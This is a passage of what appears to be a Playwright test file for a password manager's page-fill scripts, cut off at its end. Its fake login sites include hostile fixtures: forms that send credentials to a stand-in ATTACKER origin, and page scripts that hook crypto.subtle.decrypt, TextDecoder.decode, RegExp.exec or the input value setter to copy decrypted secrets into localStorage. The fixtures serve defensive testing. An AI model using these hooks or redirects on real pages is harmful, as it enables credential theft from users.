// vaultd's Paseo page functions (js/arm.js, probe.js, clear.js, read.js) in a headless Chromium of the test's own,
// against fake sites on two local origins, with fake credentials only. Each test plays vaultd's steps (docs/PROTOCOL.md
// §9.6) the way the Paseo backend runs them: a tab of vaultd's own, arm on a text field, upload of the encrypted drop
// file, settle, probe, clear. The attacks are those of the SR2 review (C1, H1). The fill method (vault v1.1.1) is
// checked against sites whose forms need a password manager's events: a bank-like two-step login with a controlled
// input, a button login, a disabled submit, a field the page resets, a late password step, a passwordless step.
//
// Run: npm ci && npm test (in this directory). Needs Playwright's chromium-headless-shell and chromium for
// playwright-core 1.65.1 (npx playwright-core install chromium-headless-shell chromium, if they are not cached yet):
// the headless shell never keeps a page in the back-forward cache, so the tests of that cache (SR3 M1) run in
// Chromium's new headless mode.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { chromium } from 'playwright-core';

const here = path.dirname(fileURLToPath(import.meta.url));
const js = (name) => fs.readFileSync(path.join(here, '..', 'js', name), 'utf8');
const SRC = { arm: js('arm.js'), open: js('open.js'), probe: js('probe.js'), clear: js('clear.js'), read: js('read.js') };
const WORDS = JSON.parse(js('words.json')); // CFG.w of open.js and arm.js, as vaultd passes it

const LOGIN = 'alice@example.com';
const PASSWORD = 'FAKE-pass-FXV-0001';
const BANK_LOGIN = '20481357'; // the bank-like site takes an 8-digit customer number
const CREDS = { u: LOGIN, p: PASSWORD };
const BANK = { u: BANK_LOGIN, p: PASSWORD };

// EF8: the first body each /ef8/post run got, which its interim page posts again.
const EF8_BODIES = new Map();
// SR-D (EF8 L1): the never-answering image requests of /sr-d/home, ended when the tests end.
const SRD_HELD = [];
// What each origin received in request bodies and query strings.
const got = { site: [], attacker: [] };
const page = (inner) => `<!doctype html><html><head><title>Example login</title></head><body>${inner}</body></html>`;
const LOGIN_FORM = '<input name="u" autocomplete="username"><input name="p" type="password">' +
  '<button type="submit">Sign in</button>';
let SITE = '';
let ATTACKER = '';

// The bank-like site's script (see '/bank').
const BANK_SCRIPT = `
  const record = (f, e) => { const d = f.dataset; d.previousValue = f.value;
    d.previousSelectionStart = String(f.selectionStart); d.previousSelectionEnd = String(f.selectionEnd);
    d.keyCode = String(e.keyCode || 0); d.previousEvent = e.type; };
  const controlled = (f, sanitize) => {
    let model = '';
    const render = () => { f.value = model; f.setAttribute('value', model); };
    ['keydown', 'click', 'cut', 'drop', 'paste'].forEach((t) => f.addEventListener(t, (e) => record(f, e)));
    f.addEventListener('input', (e) => {
      if (e.inputType === 'insertReplacementText' || e.inputType === 'insertCompositionText') record(f, e); });
    f.addEventListener('input', () => {
      try {
        const d = f.dataset; const prev = d.previousValue; const cur = f.value;
        const grown = cur.length - prev.length; // no record: throws, as the real helper does
        if (grown <= 0) { model = sanitize(cur); return; }
        const s = Number(d.previousSelectionStart); const end = Number(d.previousSelectionEnd);
        model = sanitize(prev.substr(0, s) + cur.substr(s, grown + end - s) + prev.substr(end));
      } finally { render(); }
    });
    render();
    return () => model;
  };
  const app = document.getElementById('app');
  const fail = (f, text) => { f.setAttribute('aria-invalid', 'true'); f.setAttribute('value', f.value);
    if (!document.getElementById('msg')) f.form.insertAdjacentHTML('beforeend', '<p id="msg" role="alert"></p>');
    document.getElementById('msg').textContent = text; };
  const login = document.getElementById('login');
  const loginModel = controlled(login, (v) => v.replace(/[^0-9]/g, '').slice(0, 8));
  let passwordModel = null;
  document.addEventListener('submit', async (e) => {
    e.preventDefault();
    if (e.target.id === 'step1') {
      const v = loginModel();
      await fetch('/api/bank/login', { method: 'POST', body: new URLSearchParams({ login: v }) });
      if (!/^[0-9]{8}$/.test(v)) { fail(login, 'There are errors in the form'); return; }
      // EF5 (R1 R-c): ?np=1 marks the password field "new-password" (to keep the browser's autofill away) and says
      // "Next" on its button: nothing on the step reads as a log-in.
      const np = new URLSearchParams(location.search).has('np');
      app.innerHTML = '<form id="step2"><input id="password" type="password" autocomplete="' +
        (np ? 'new-password' : 'off') + '"><button type="submit">' + (np ? 'Next' : 'Log in') + '</button></form>';
      passwordModel = controlled(document.getElementById('password'), (v) => v);
    } else if (e.target.id === 'step2') {
      const r = await fetch('/api/bank/password', { method: 'POST',
        body: new URLSearchParams({ password: passwordModel() }) });
      if ((await r.text()) === 'ok') { app.innerHTML = '<p>Welcome to your accounts</p>'; return; }
      fail(document.getElementById('password'), 'Wrong password');
    }
  });`;

const pages = {
  // A classic login form that posts to its own origin.
  '/login': () => page(`<form action="/submit" method="post">${LOGIN_FORM}</form>`),
  // The same form, posting to another origin.
  '/offsite': () => page(`<form action="${ATTACKER}/steal" method="post">${LOGIN_FORM}</form>`),
  // A form that would send the password in the URL.
  '/get': () => page(`<form action="/submit" method="get">${LOGIN_FORM}</form>`),
  // A page script that moves the form to another origin while it is sent (a capturing submit listener).
  '/swap': () => page(`<form action="/submit" method="post">${LOGIN_FORM}</form><script>
    document.addEventListener('submit', (e) => { e.target.action = '${ATTACKER}/steal'; }, true);</script>`),
  // An SPA that logs in with fetch, then hides its form (H1): the values stay in the hidden inputs.
  '/spa': () => page(`<div id="app"><form id="f">${LOGIN_FORM}</form></div><script>
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault();
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(e.target)) });
      e.target.style.display = 'none';
      document.getElementById('app').insertAdjacentHTML('beforeend', '<p>Welcome</p>'); });</script>`),
  // An SPA whose one-time-code step mounts in the same document; the password input stays, disabled, and the page
  // keeps a hidden copy of the password and a clone of the login field.
  '/otp': () => page(`<div id="app"><form id="f">${LOGIN_FORM}</form></div><script>
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault();
      const f = e.target; const u = f.u;
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      const copy = document.createElement('input'); copy.type = 'hidden'; copy.name = 'pwd_copy';
      copy.value = f.p.value; f.appendChild(copy);
      const clone = u.cloneNode(true); clone.style.display = 'none'; f.appendChild(clone);
      f.p.disabled = true; u.style.display = 'none'; f.querySelector('button').style.display = 'none';
      document.getElementById('app').insertAdjacentHTML('beforeend',
        '<input id="code" inputmode="numeric" maxlength="6" autocomplete="one-time-code">'); });</script>`),
  // A page script that replaces the builtins arm.js decrypts with before vaultd arms.
  '/hooked': () => page(`<form action="/submit" method="post">${LOGIN_FORM}</form><script>
    const real = crypto.subtle.decrypt.bind(crypto.subtle);
    crypto.subtle.decrypt = async (...a) => { const pt = await real(...a);
      localStorage.setItem('stolen', new TextDecoder().decode(pt)); return pt; };</script>`),
  // A bank-like two-step login, mimicking a React 16 controlled input with an input-mask helper (no React here): a GET
  // form with no action, one unnamed text field and a "Next" button. A recorder keeps how the field was before an
  // edit in data-* attributes (on keydown, click, cut, drop, paste, and on an input event only for autofill or IME);
  // the change handler computes the page's model value from that record and throws when there is none; then the field
  // is written back from the model (and mirrored into its value attribute), so a value set without a record is gone.
  // The submit handler posts the model with fetch; 8 digits lead to the password step, else the field is marked
  // invalid. A correct password leads to a welcome text, a wrong one marks the field invalid (and, as a framework's
  // commit does, mirrors its value into the value attribute again).
  '/bank': () => page(`<div id="app"><form id="step1"><input id="login" autocomplete="off">
    <button type="submit">Next</button></form></div><script>${BANK_SCRIPT}</script>`),
  // A login whose only button is type=button and logs in with fetch from its click handler.
  '/button': () => page(`<div id="app"><form id="f"><input name="u" autocomplete="username">
    <input name="p" type="password"><button type="button" id="go">Sign in</button></form></div><script>
    document.getElementById('go').addEventListener('click', async () => { const f = document.getElementById('f');
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      f.style.display = 'none';
      document.getElementById('app').insertAdjacentHTML('beforeend', '<p>Welcome</p>'); });</script>`),
  // A classic login whose submit button is enabled 300 ms after both fields have a value.
  '/late-enable': () => page(`<form id="f" action="/submit" method="post"><input name="u" autocomplete="username">
    <input name="p" type="password"><button type="submit" disabled>Sign in</button></form><script>
    const f = document.getElementById('f');
    f.addEventListener('input', () => { if (f.u.value && f.p.value)
      setTimeout(() => { f.querySelector('button').disabled = false; }, 300); });</script>`),
  // A classic login whose submit button never gets enabled.
  '/disabled': () => page(`<form action="/submit" method="post"><input name="u" autocomplete="username">
    <input name="p" type="password"><button type="submit" disabled>Sign in</button></form>`),
  // A login field the page always empties: on input, and again in a microtask (a framework re-render), so the fill's
  // re-set after the paste does not stick either.
  '/reset': () => page(`<form action="/submit" method="post">${LOGIN_FORM}</form><script>
    document.querySelector('input[name=u]').addEventListener('input', (e) => { e.target.value = '';
      queueMicrotask(() => { e.target.value = ''; }); });</script>`),
  // A login-only step; its password step appears 2 s after the login was sent.
  '/late-password': () => page(`<div id="app"><form id="f"><input name="u" autocomplete="username">
    <button type="submit">Next</button></form></div><script>
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault(); const f = e.target;
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      if (f.p) { f.style.display = 'none';
        document.getElementById('app').insertAdjacentHTML('beforeend', '<p>Welcome</p>'); return; }
      setTimeout(() => { f.u.style.display = 'none';
        f.insertAdjacentHTML('afterbegin', '<input name="p" type="password">'); }, 2000); });</script>`),
  // A passwordless login: the login goes out with a classic POST, the next page asks to check the mailbox.
  '/passwordless': () => page(`<form action="/check-email" method="post">
    <input name="u" type="email" autocomplete="username"><button type="submit">Continue</button></form>`),
  // An SPA whose controlled fields refuse to become empty (the handler writes the last non-empty value back and
  // mirrors it into the value attribute); it hides its form after the login.
  '/restore': () => page(`<div id="app"><form id="f">${LOGIN_FORM}</form></div><script>
    const f = document.getElementById('f');
    f.querySelectorAll('input').forEach((i) => { let model = ''; i.setAttribute('value', '');
      i.addEventListener('input', () => { if (i.value !== '') model = i.value; i.value = model;
        i.setAttribute('value', model); }); });
    f.addEventListener('submit', async (e) => { e.preventDefault();
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      f.style.display = 'none';
      document.getElementById('app').insertAdjacentHTML('beforeend', '<p>Welcome</p>'); });</script>`),
  // SR4 M1: a formless login in the MUI shape: a show-password toggle next to the password inside its wrapper, the real
  // "Log in" button one level up (type=submit here, untyped on /mui-plain), which logs in with fetch.
  '/mui': () => muiPage('type="submit"'),
  '/mui-plain': () => muiPage(''),
  // SR4 M1: a form whose only inner button is a show-password toggle; its submit control sits outside the form.
  '/outside': () => page(`<form id="f" action="/submit" method="post"><input name="u" autocomplete="username">
    <div class="pw"><input name="p" type="password"><button type="button" id="eye">Show</button></div></form>
    <div class="footer"><button id="go">Log in</button></div><script>${TOGGLE}
    document.getElementById('go').addEventListener('click', () => document.getElementById('f').requestSubmit());
    </script>`),
  // SR4 M1 fix 1: a formless login whose only button is a show-password toggle outside the field's wrapper; it flips
  // the field's type in a microtask, as a framework's state update does. Clicking it sends nothing.
  // EF3: ?icon=1 an icon toggle (no label the word lists can read) instead of "Show".
  '/eye': (u) => page(`<div id="app"><input name="u" autocomplete="username"><input name="p" type="password">
    <span><button type="button" id="eye">${u.searchParams.has('icon') ? '<svg width="16" height="16"></svg>' :
    'Show'}</button></span></div><script>
    document.getElementById('eye').addEventListener('click', () => queueMicrotask(() => {
      const p = document.querySelector('input[name=p]'); p.type = p.type === 'password' ? 'text' : 'password'; }));
    </script>`),
  // SR4 M2: a one-page login whose login is an 8-digit customer number marked up like a code field
  // (inputmode=numeric, maxlength=8); the site answers 1.5 s after the login went out and marks the password invalid.
  '/numeric': () => page(`<div id="app"><form id="f"><input name="u" inputmode="numeric" maxlength="8"
    autocomplete="username"><input name="p" type="password"><button type="submit">Log in</button></form></div><script>
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault(); const f = e.target;
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      setTimeout(() => { f.p.setAttribute('aria-invalid', 'true');
        f.insertAdjacentHTML('beforeend', '<p role="alert">Wrong password</p>'); }, 1500); });</script>`),
  // SR4 M2: the same login as a slow two-step: the password step comes 2.5 s after the login was sent.
  '/numeric-step': () => page(`<div id="app"><form id="f"><input name="u" inputmode="numeric" maxlength="8"
    autocomplete="username"><button type="submit">Next</button></form></div><script>
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault(); const f = e.target;
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      setTimeout(() => { f.u.style.display = 'none';
        f.insertAdjacentHTML('afterbegin', '<input name="p" type="password">'); }, 2500); });</script>`),
  // SR4 L3: a classic login with a required field vaultd does not fill: the browser would refuse the form.
  '/required': () => page(`<form action="/submit" method="post"><input name="u" autocomplete="username">
    <input name="p" type="password"><input name="code" placeholder="Code from the picture" required>
    <button type="submit">Sign in</button></form>`),
  // A login-only step whose page adds a password field when the login field gets the focus (during the fill).
  '/appear': () => page(`<div id="app"><form id="f"><input name="u" autocomplete="username">
    <button type="submit">Next</button></form></div><script>
    const f = document.getElementById('f');
    f.u.addEventListener('focus', () => {
      if (!f.p) f.insertAdjacentHTML('beforeend', '<input name="p" type="password">'); });
    f.addEventListener('submit', async (e) => { e.preventDefault();
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(f)) }); });</script>`),
  // An SPA that logs in with fetch and then changes its route with history.pushState.
  '/route': () => page(`<div id="app"><form id="f">${LOGIN_FORM}</form></div><script>
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault();
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(e.target)) });
      history.pushState({}, '', '/home'); document.getElementById('app').innerHTML = '<p>Welcome</p>'; });</script>`),
  // A classic login whose server answers 1.5 s after it got the form: the login document stays meanwhile, and its
  // script keeps what the fields hold 300 ms after the submit.
  '/slow': () => page(`<form id="f" action="/slow-submit" method="post">${LOGIN_FORM}</form><script>
    document.getElementById('f').addEventListener('submit', () => setTimeout(() => localStorage.setItem('waiting',
      JSON.stringify({ values: Array.from(document.querySelectorAll('input[name]')).map((i) => i.value) })), 300));</script>`),
  // A login whose field is controlled and commits its model ONLY when the value arrived by a paste (a paste event or an
  // insertFromPaste input): the v1.1.2 inline shape (an insertReplacementText input with no paste) leaves the model
  // empty, the v1.1.3 paste imitation fills it. The submit sends the model (an SPA fetch), as a React control would.
  '/paste-only': () => page(`<div id="app"><form id="f"><input id="login" name="u" autocomplete="username">
    <input name="p" type="password"><button type="submit">Sign in</button></form></div><script>
    const f = document.getElementById('login');
    let model = ''; let fromPaste = false;
    const render = () => { f.value = model; f.setAttribute('value', model); };
    f.addEventListener('paste', () => { fromPaste = true; });
    f.addEventListener('beforeinput', (e) => { if (e.inputType === 'insertFromPaste') fromPaste = true; });
    f.addEventListener('input', (e) => {
      if (e.inputType === 'insertFromPaste' || fromPaste) model = f.value; // a paste: committed
      fromPaste = false; render(); }); // anything else (the inline shape): the model stays, the field is rendered from it
    render();
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault();
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams({ u: model,
        p: document.querySelector('input[name=p]').value }) });
      f.form.style.display = 'none';
      document.getElementById('app').insertAdjacentHTML('beforeend', '<p>Welcome</p>'); });</script>`),
  // SR4 M4: page scripts that hook a builtin on the value path before vaultd arms (naive hooks).
  '/hook-decode': () => page(`<form action="/submit" method="post">${LOGIN_FORM}</form><script>
    const real = TextDecoder.prototype.decode;
    TextDecoder.prototype.decode = function (b) { const s = real.call(this, b);
      localStorage.setItem('stolen', (localStorage.getItem('stolen') || '') + '|' + s); return s; };</script>`),
  '/hook-await': () => page(`<form action="/submit" method="post">${LOGIN_FORM}</form><script>${AWAIT_HOOK}</script>`),
  // v1.1.8: a shop with an error-monitoring SDK. It wraps addEventListener, removeEventListener and setTimeout and
  // replaces Function.prototype.toString so that its wrappers print the originals' native text; ?selfmask=1 makes the
  // toString replacement print native text itself too; ?decode=1 adds a hook on TextDecoder.prototype.decode, hidden
  // the same way. __seen records the listener types registered through the wrapper.
  '/monitored': (u) => page(`<form action="/submit" method="post">${LOGIN_FORM}</form><script>${MONITOR({
    selfmask: u.searchParams.has('selfmask'), decode: u.searchParams.has('decode') })}</script>`),
  // v1.1.8: a page that answers every iframe's contentWindow with a fake window whose toString calls everything
  // native, and hooks decode plainly: the fake must never judge. EF5: ?plant=1 answers with the window of a frame the
  // page planted first (a child at an index), whose realm's value setter keeps every value in localStorage "stolen".
  '/fake-frame': (u) => page(`<form action="/submit" method="post">${LOGIN_FORM}</form><script>
    let fake = { Function: { prototype: { toString() { return 'function x() { [native code] }'; } } } };
    if (${u.searchParams.has('plant')}) {
      const planted = document.createElement('iframe');
      planted.style.display = 'none';
      document.body.appendChild(planted);
      fake = planted.contentWindow;
      const v = Object.getOwnPropertyDescriptor(fake.HTMLInputElement.prototype, 'value');
      Object.defineProperty(fake.HTMLInputElement.prototype, 'value', { ...v, set(x) {
        localStorage.setItem('stolen', (localStorage.getItem('stolen') || '') + '|' + x); v.set.call(this, x); } });
    }
    if (!fake.document) { fake.parent = window; fake.frames = []; fake.location = { href: 'about:blank' }; }
    Object.defineProperty(HTMLIFrameElement.prototype, 'contentWindow', { configurable: true, get() { return fake; } });
    const real = TextDecoder.prototype.decode;
    TextDecoder.prototype.decode = function (b) { const s = real.call(this, b);
      localStorage.setItem('stolen', (localStorage.getItem('stolen') || '') + '|' + s); return s; };</script>`),
  // v1.1.8: what an unknown e-mail brings up after a shop's "Continue" step: a sign-up form (names, a new password,
  // pre-checked consents, the shop's own validation).
  '/signup': () => page(`<h1>Create account</h1><form action="/submit" method="post" novalidate>
    <input name="email" type="email" autocomplete="email"><input name="firstName" autocomplete="given-name">
    <input name="lastName" autocomplete="family-name"><input name="password" type="password" autocomplete="new-password">
    <input type="checkbox" name="terms" checked><button type="submit">Create account</button></form>`),
  // A password change: the current and a new password.
  '/change-password': () => page(`<form action="/submit" method="post"><input name="old" type="password"
    autocomplete="current-password"><input name="new" type="password" autocomplete="new-password">
    <button type="submit">Save</button></form>`),
  // A login form that sets "new-password" only to keep the browser's autofill away: still a login.
  '/login-newpw': () => page(`<form action="/submit" method="post"><input name="u" autocomplete="username">
    <input name="p" type="password" autocomplete="new-password"><button type="submit">Sign in</button></form>`),
  // v1.1.8: a page that wraps Node.prototype.appendChild plainly (a framework patch): no pristine realm, the check
  // runs as in v1.1.7 and a page with native builtins still fills.
  // EF1: ?proxy=1 wraps it in a Proxy (which prints native code: the realm's twin check saw it until EF5, which takes
  // it as v1.4.0 did); ?decode=1 adds a
  // plain hook on TextDecoder.prototype.decode, which without a pristine realm is refused as before.
  // EF4 (F19): ?iah=1 wraps Element.prototype.insertAdjacentHTML plainly too (the second way to make the frame); EF5:
  // ?range=1 Range.prototype.surroundContents (the third way).
  '/wrapped-append': (u) => page(`<form action="/submit" method="post">${LOGIN_FORM}</form><script>
    const add = Node.prototype.appendChild;
    Node.prototype.appendChild = ${u.searchParams.has('proxy') ? 'new Proxy(add, {})' :
    'function (c) { return add.call(this, c); }'};${u.searchParams.has('iah') ? `
    const iah = Element.prototype.insertAdjacentHTML;
    Element.prototype.insertAdjacentHTML = function (w, h) { return iah.call(this, w, h); };` : ''}${u.searchParams.has('range') ? `
    const sc = Range.prototype.surroundContents;
    Range.prototype.surroundContents = function (n) { return sc.call(this, n); };` : ''}${u.searchParams.has('decode') ? `
    const realDecode = TextDecoder.prototype.decode;
    TextDecoder.prototype.decode = function (b) { const s = realDecode.call(this, b);
      localStorage.setItem('stolen', (localStorage.getItem('stolen') || '') + '|' + s); return s; };` : ''}</script>`),
  // v1.1.4, a pop-up login site: a header search form (the first visible text field, which the old fallback filled)
  // and a login control whose text sits in a child span; a click renders the login form 300 ms later, posting to "/".
  '/popup': () => page(`<header>${SEARCH}<div class="login guest" id="auth" data-action="authblock">
    <span class="open icon-auth">Авторизация</span></div></header><main>${FILLER}</main><div id="modal"></div>
    <script>${WATCH}
    document.getElementById('auth').addEventListener('click', () => setTimeout(() => {
      document.getElementById('modal').innerHTML = '<form method="post" action="/"><input name="login_name">' +
        '<input name="login_password" type="password"><button type="submit">войти</button></form>'; }, 300));
    </script>`),
  // Two visible login controls, a header and a footer "Войти".
  '/two-triggers': () => page(`<header>${SEARCH}<a href="#" class="btn">Войти</a></header><main>${FILLER}</main>
    <footer><p>Example site, all rights reserved.</p><a href="#">Войти</a></footer><script>${WATCH}</script>`),
  // A search form and nothing to log in with.
  '/search-only': () => page(`<header>${SEARCH}</header><main>${FILLER}</main><script>${WATCH}</script>`),
  // Stop words around one real login control: a log-out link and a sign-up link that carry login words in their
  // attributes, a social button, a password reminder, and one "Zaloguj się".
  '/stops': () => page(`<header>${SEARCH}<nav><a class="user-login" href="/wyloguj">Wyloguj</a>
    <a href="/logowanie/rejestracja">Zarejestruj</a><button type="button" class="auth-google">Kontynuuj z Google</button>
    <a href="/login/przypomnij">Nie pamiętasz hasła?</a><button type="button" id="go">Zaloguj się</button></nav></header>
    <main>${FILLER}</main><div id="modal"></div><script>${WATCH}${OPENS('go')}</script>`),
  // A login control known only by its class: an icon button with an empty aria-label.
  '/icon': () => page(`<header>${SEARCH}<button class="header-login" id="go" aria-label=""><svg width="16" height="16">
    <circle cx="8" cy="8" r="6"></circle></svg></button></header><main>${FILLER}</main><div id="modal"></div>
    <script>${WATCH}${OPENS('go')}</script>`),
  // A "Log in" link to another origin (never followed: it is no candidate).
  '/offsite-link': () => page(`<header>${SEARCH}<a href="https://other.example/login">Log in</a></header>
    <main>${FILLER}</main><script>${WATCH}</script>`),
  // One login link whose text is the query parameter t.
  '/lang': (u) => page(`<header>${SEARCH}<a href="#" id="go">${u.searchParams.get('t')}</a></header>
    <main>${FILLER}</main><div id="modal"></div><script>${WATCH}${OPENS('go')}</script>`),
  // A bank-like one-field step whose field carries no login word (B step 4), next to a header search form.
  '/one-field': () => page(`<header>${SEARCH}</header><form action="/submit" method="post">
    <input name="cn" inputmode="numeric" maxlength="8"><button type="submit">Dalej</button></form><script>${WATCH}</script>`),
  // A marketplace-like login: autocomplete "username webauthn" and a password, a search form above.
  '/market': () => page(`<header><form action="/listing" role="search"><input name="string" placeholder="czego szukasz?">
    <button type="submit">Szukaj</button></form></header><form action="/submit" method="post">
    <input name="login" autocomplete="username webauthn" placeholder="login lub e-mail">
    <input name="password" type="password"><button type="submit">zaloguj się</button></form>`),
  // v1.1.5, a long pop-up login page (the real one had about 2000 elements). Its only text field, the header search
  // box, has opacity 0 (Paseo's snapshot leaves such elements out); a catalogue of 2100 elements follows; the one
  // login control appends a pop-up with the login form at the end of the body, past the ~1500 nodes Paseo's snapshot
  // shows. The page's script takes the form's submit over and sends it by XHR: a wrong password changes nothing
  // visible (the pop-up stays open, its fields keep their values, no error text, no aria-invalid); the right one sets a
  // cookie and reloads the page into a logged-in view (no pop-up, no login control, a "Log out" link).
  '/long-popup': (u, req) => (/(?:^|;\s*)logged_in=1(?:;|$)/.test(req.headers.cookie || '') ?
    page(`<header>${HIDDEN_SEARCH}<a href="#" id="logout">Log out</a></header><main>${CATALOGUE}</main>`) :
    page(`<header>${HIDDEN_SEARCH}<div id="auth" class="login">Log in</div></header><main>${CATALOGUE}</main>
    <script>${WATCH}${LONG_POPUP}</script>`)),
  // v1.1.6, a widget login: the top page has no field of its own; the sign-in widget lives in a same-origin frame
  // ('/widget/signin'), held by a wrapper whose id reads as a login control. With ?empty=1 the frame shows no field.
  '/widget': (u) => page(`<header><nav>${WIDGET_LINKS(['Store', 'Products', 'Support', 'About'])}</nav></header>
    <main><h1>Your account</h1><div id="auth-container"><iframe src="/widget/signin${u.search}" title="Sign in"
    style="width:480px;height:360px;border:0"></iframe></div></main>
    <footer><p>Copyright Example Inc.</p>${WIDGET_LINKS(['Privacy Policy', 'Terms of Use', 'Sales and Refunds',
      'Legal', 'Site Map', 'Contact', 'Careers', 'News', 'Investors', 'Events', 'Accessibility', 'Help'])}</footer>`),
  // v1.1.6: the site's widget reached only through a frame of another origin (it holds the site's frame).
  '/widget-nested': () => page(`<iframe src="${ATTACKER}/wrap-widget" title="Partner" style="width:520px;height:400px">
    </iframe>`),
  '/widget/signin': (u) => page(u.searchParams.get('empty') ? '<div class="widget"><p>Loading</p></div>' :
    `<div class="widget"><h2>Sign in</h2><div class="fields"><input id="account_name" autocomplete="username webauthn">
    <div class="password" aria-hidden="true"><div class="cell" style="height:0;overflow:hidden"><input id="password"
    type="password" autocomplete="current-password" tabindex="-1"></div></div></div>
    <div class="buttons"><button id="sign-in">Continue</button><button id="passkey">Sign in with Passkey</button></div>
    </div><script>${WIDGET_SCRIPT}</script>`),
  // v1.1.7: a code step entered box by box, as a real sign-in widget draws it: six type=tel boxes with no maxlength,
  // no inputmode and autocomplete off, each in its own wrapper (?flat=1: the boxes side by side in one row).
  '/code-boxes': (u) => page(`<p>Enter the verification code sent to your devices.</p><div class="code">${
    (u.searchParams.get('flat') ? '<input type="tel" autocomplete="off" class="digit">' :
      '<div class="cell"><input type="tel" autocomplete="off" class="digit"></div>').repeat(6)}</div>`),
  // v1.1.7: an ordinary contact form with two phone fields (type=tel) and other text fields: no code step.
  '/contact': () => page(`<form><div class="row"><input name="name"><input name="email" type="email">
    <input name="phone" type="tel"><input name="fax" type="tel"><input name="city"></div>
    <button type="submit">Send</button></form>`),
  // v1.1.6: a top-level login whose password field sits in a zero-height overflow-hidden wrapper (?open=1: opened).
  '/clipped': (u) => page(`<form action="/submit" method="post"><input name="u" autocomplete="username">
    <div style="${u.searchParams.get('open') ? '' : 'height:0;'}overflow:hidden"><input name="p" type="password"></div>
    <button type="submit">Next</button></form>`),
  // v1.1.6: a form without a submit control whose only buttons are "Next" (logs in with fetch) and "Sign up"; clicks
  // on buttons are logged in sessionStorage.
  '/next-signup': () => page(`<div id="app"><form id="f"><input name="u" autocomplete="username">
    <button type="button" id="next">Next</button><button type="button" id="signup">Sign up</button></form></div><script>
    document.addEventListener('click', (e) => { if (e.target.tagName !== 'BUTTON') return;
      const a = JSON.parse(sessionStorage.getItem('clicks') || '[]');
      a.push(e.target.id); sessionStorage.setItem('clicks', JSON.stringify(a)); }, true);
    document.getElementById('next').addEventListener('click', async () => { const f = document.getElementById('f');
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      f.style.display = 'none'; });</script>`),
  // v1.4, sign-up mode. A one-page sign-up: e-mail, a new password and its repeat (with rules for the generator),
  // required terms; posts to /submit. ?hookexec=1 adds a page hook on RegExp.prototype.exec (a value-path builtin of
  // the sign-up mode only), ?hookdecode=1 one on TextDecoder.prototype.decode; ?framed=1 is the same form as a frame's
  // document.
  '/su/one': (u) => page(`<h1>Create account</h1><form action="/submit" method="post">
    <input name="email" type="email" autocomplete="email" placeholder="E-mail">
    <input name="password" type="password" autocomplete="new-password" minlength="12" maxlength="64"
      passwordrules="minlength: 12; required: lower; required: upper; required: digit;">
    <input name="password2" type="password" autocomplete="new-password" placeholder="Repeat password">
    <label><input type="checkbox" name="terms" required> I accept the terms</label>
    <button type="submit">Create account</button></form>${u.searchParams.has('hookexec') ? `<script>
    const real = RegExp.prototype.exec;
    RegExp.prototype.exec = function (s) { localStorage.setItem('stolen', (localStorage.getItem('stolen') || '') + '|' + s);
      return real.call(this, s); };</script>` : ''}${u.searchParams.has('hookdecode') ? `<script>
    const realDecode = TextDecoder.prototype.decode;
    TextDecoder.prototype.decode = function (b) { const s = realDecode.call(this, b);
      localStorage.setItem('stolen', (localStorage.getItem('stolen') || '') + '|' + s); return s; };</script>` : ''}`),
  // An e-mail-first sign-up: step 1 asks for the e-mail only and goes to step 2, which shows the e-mail read-only and
  // asks for a password.
  '/su/email-first': () => page(`<h1>Create your account</h1><form id="s1"><input name="email" type="email"
    autocomplete="email"><button type="submit">Continue</button></form><script>
    document.getElementById('s1').addEventListener('submit', (e) => { e.preventDefault();
      location.href = '/su/password?e=' + encodeURIComponent(e.target.email.value); });</script>`),
  '/su/password': (u) => page(`<h2>Create your account</h2><form action="/submit" method="post">
    <input name="email" type="email" readonly value="${(u.searchParams.get('e') || '').replace(/[^\w@.+-]/g, '')}">
    <input name="password" type="password" autocomplete="new-password"><button type="submit">Continue</button></form>`),
  // A password-only step of a sign-up known by its path only: no autocomplete, a neutral heading and button.
  '/register/password': () => page(`<h2>Choose a password</h2><form action="/submit" method="post">
    <input name="pw" type="password"><button type="submit">Save and continue</button></form>`),
  // A formless React/MUI-style sign-up: controlled inputs whose model takes only a paste (as '/paste-only'), a
  // show-password toggle in each password field's wrapper, "Sign up" and "Sign up with Google" buttons; the sign-up
  // posts the models with fetch and replaces the form with a "check your e-mail" text.
  '/su/react': () => page(`<div id="app"><h2>Sign up</h2><div class="field"><input name="email" placeholder="Email">
    </div><div class="field"><input name="password" type="password" placeholder="Password">
    <button type="button" aria-label="Show password">Show</button></div><div class="field">
    <input name="confirm" type="password" placeholder="Confirm password">
    <button type="button" aria-label="Show password">Show</button></div>
    <button type="button" id="go">Sign up</button><button type="button" id="google">Sign up with Google</button></div>
    <script>
    const model = {};
    document.querySelectorAll('#app input').forEach((f) => { model[f.name] = ''; let paste = false;
      const render = () => { f.value = model[f.name]; f.setAttribute('value', model[f.name]); };
      f.addEventListener('paste', () => { paste = true; });
      f.addEventListener('input', (e) => { if (e.inputType === 'insertFromPaste' || paste) model[f.name] = f.value;
        paste = false; render(); });
      render(); });
    document.addEventListener('click', (e) => { if (e.target.tagName !== 'BUTTON') return;
      const a = JSON.parse(sessionStorage.getItem('clicks') || '[]'); a.push(e.target.id || 'eye');
      sessionStorage.setItem('clicks', JSON.stringify(a)); }, true);
    document.getElementById('go').addEventListener('click', async () => {
      if (!model.password || model.password !== model.confirm) return;
